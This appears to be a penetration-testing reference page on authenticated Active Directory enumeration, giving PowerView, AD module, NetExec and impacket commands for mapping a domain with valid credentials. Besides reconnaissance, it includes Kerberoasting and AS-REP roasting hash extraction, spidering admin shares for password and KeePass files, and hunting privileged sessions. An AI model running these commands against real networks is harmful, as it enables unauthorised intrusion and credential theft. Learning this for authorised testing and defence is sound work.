# Authenticated Enumeration

Once you hold valid domain credentials (or a domain-joined shell), enumerate domain policies, users, groups, computers, OUs, GPOs, ACLs, shares, local admin rights, and trusts.

---

## 1. Domain, DCs & Password Policy

{% tabs %}
{% tab title="Windows (PowerView)" %}
```powershell
Get-Domain
Get-DomainController
Get-DomainPolicyData | Select-Object -ExpandProperty SystemAccess
```
{% endtab %}
{% tab title="Windows (AD Module)" %}
```powershell
Get-ADDomain
Get-ADDomainController -Filter *
Get-ADDefaultDomainPasswordPolicy
```
{% endtab %}
{% tab title="Linux" %}
```bash
nxc smb <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --pass-pol
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M maq
```
{% endtab %}
{% endtabs %}

---

## 2. Users & Service Accounts

{% tabs %}
{% tab title="Windows (PowerView)" %}
```powershell
Get-DomainUser | Select-Object samaccountname, description
Get-DomainUser -Identity <USER>
Get-DomainUser -AdminCount
Get-DomainUser -SPN | Select-Object samaccountname, serviceprincipalname
Get-DomainUser -PreauthNotRequired | Select-Object samaccountname
```
{% endtab %}
{% tab title="Windows (AD Module)" %}
```powershell
Get-ADUser -Filter * -Properties Description | Select-Object SamAccountName, Description
Get-ADUser -Identity <USER> -Properties *
Get-ADUser -Filter {AdminCount -eq 1}
Get-ADUser -Filter "ServicePrincipalName -like '*'" -Properties ServicePrincipalName
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true}
```
{% endtab %}
{% tab title="Linux" %}
```bash
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --users
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M user-desc
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --kerberoast kerberoast.txt
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --asreproast asrep.txt
```
{% endtab %}
{% endtabs %}

---

## 3. Groups & Protected Accounts (`AdminSDHolder`)

`AdminSDHolder` (`CN=AdminSDHolder,CN=System,<BASE_DN>`) protects privileged accounts (`adminCount = 1`). Every 60 minutes, **SDProp** on the PDC Emulator overwrites their ACLs with `AdminSDHolder`'s ACL and disables inheritance.

{% tabs %}
{% tab title="Windows (PowerView)" %}
```powershell
Get-DomainGroup *admin*
Get-DomainGroupMember -Identity 'Domain Admins' -Recurse
Get-DomainGroup -AdminCount
Get-DomainObjectAcl -Identity "CN=AdminSDHolder,CN=System,<BASE_DN>" -ResolveGUIDs
```
{% endtab %}
{% tab title="Windows (AD Module)" %}
```powershell
Get-ADGroup -Filter {Name -like "*admin*"}
Get-ADGroupMember -Identity 'Domain Admins' -Recursive
```
{% endtab %}
{% tab title="Linux" %}
```bash
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --groups
```
{% endtab %}
{% endtabs %}

---

## 4. Computers, OUs & GPOs

{% tabs %}
{% tab title="Windows (PowerView)" %}
```powershell
Get-DomainComputer | Select-Object samaccountname, dnshostname, operatingsystem
Get-DomainOU | Select-Object name, gplink
(Get-DomainOU -Identity <OU>).distinguishedname |
  ForEach-Object { Get-DomainComputer -SearchBase $_ } | Select-Object name
Get-DomainGPO | Select-Object displayname, name, gpcfilesyspath
```
{% endtab %}
{% tab title="Windows (AD Module / GP)" %}
```powershell
Get-ADComputer -Filter * -Properties OperatingSystem, DNSHostName
Get-ADOrganizationalUnit -Filter * -Properties gPLink
Get-GPO -All   # Requires GroupPolicy module
```
{% endtab %}
{% tab title="Linux" %}
```bash
nxc smb <TARGET_IP_OR_RANGE> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN>
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --computers
```
{% endtab %}
{% endtabs %}

---

## 5. ACL Enumeration

{% hint style="warning" %}
Always pass `-ResolveGUIDs` in PowerView so ObjectGUIDs and ExtendedRight GUIDs translate into readable rights (`GenericAll`, `WriteDacl`, `DS-Replication-Get-Changes-All`).
{% endhint %}

{% tabs %}
{% tab title="Windows (PowerView)" %}
```powershell
# ACLs on a high-value target
Get-DomainObjectAcl -Identity 'Domain Admins' -ResolveGUIDs

# ACLs held by a specific user/group
Get-DomainObjectAcl -ResolveGUIDs |
  Where-Object { $_.IdentityReferenceName -match '<USER_OR_GROUP>' }

# Non-default interesting ACLs
Find-InterestingDomainAcl -ResolveGUIDs |
  Where-Object { $_.IdentityReferenceName -match '<USER_OR_GROUP>' }
```
{% endtab %}
{% tab title="Linux" %}
```bash
# Use BloodHound.py or dacledit.py to inspect ACEs
impacket-dacledit -principal '<USER>' -target '<TARGET_OBJECT>' -dc-ip <DC_IP> '<DOMAIN>/<USER>:<PASSWORD>' -action read
```
{% endtab %}
{% endtabs %}

---

## 6. Shares, Local Admin & Active Sessions

{% tabs %}
{% tab title="Windows (PowerView)" %}
```powershell
# Readable shares
Find-DomainShare -CheckShareAccess

# Hosts where current user is Local Admin
Find-LocalAdminAccess

# WinRM-accessible Local Admin hosts
. C:\AD\Tools\Find-PSRemotingLocalAdminAccess.ps1
Find-PSRemotingLocalAdminAccess

# Active user sessions / hunt privileged sessions
Get-NetSession -ComputerName <TARGET>
Invoke-SessionHunter -NoPortScan -RawResults
Find-DomainUserLocation

# Remote local Administrators group
Get-NetLocalGroupMember -ComputerName <TARGET> -GroupName Administrators
```
{% endtab %}
{% tab title="Linux" %}
```bash
# Shares + spider for sensitive files
nxc smb <TARGET_IP_OR_RANGE> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --shares
nxc smb <TARGET_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --spider "C$" --pattern "unattend*,*.kdbx,*.config,pass*"

# Check where user has Local Admin (prints "(Pwn3d!)")
nxc smb <TARGET_IP_OR_RANGE> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN>
nxc winrm <TARGET_IP_OR_RANGE> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN>

# Active logged-on users & sessions
nxc smb <TARGET_IP_OR_RANGE> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> --loggedon-users --sessions
```
{% endtab %}
{% endtabs %}

---

## 7. Domain & Forest Trusts

{% tabs %}
{% tab title="Windows (PowerView / AD)" %}
```powershell
Get-DomainTrust
Get-ForestDomain | ForEach-Object { Get-DomainTrust -DomainName $_.Name }
Get-ADTrust -Filter *
(Get-ADForest).Domains
```
{% endtab %}
{% tab title="Linux" %}
```bash
nxc ldap <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -M get-desc-users
# Or via ldapsearch on objectClass=trustedDomain
ldapsearch -x -H ldap://<DC_IP> -D "<USER>@<DOMAIN>" -w '<PASSWORD>' -b "<BASE_DN>" "(objectClass=trustedDomain)" name trustDirection trustType trustAttributes
```
{% endtab %}
{% endtabs %}

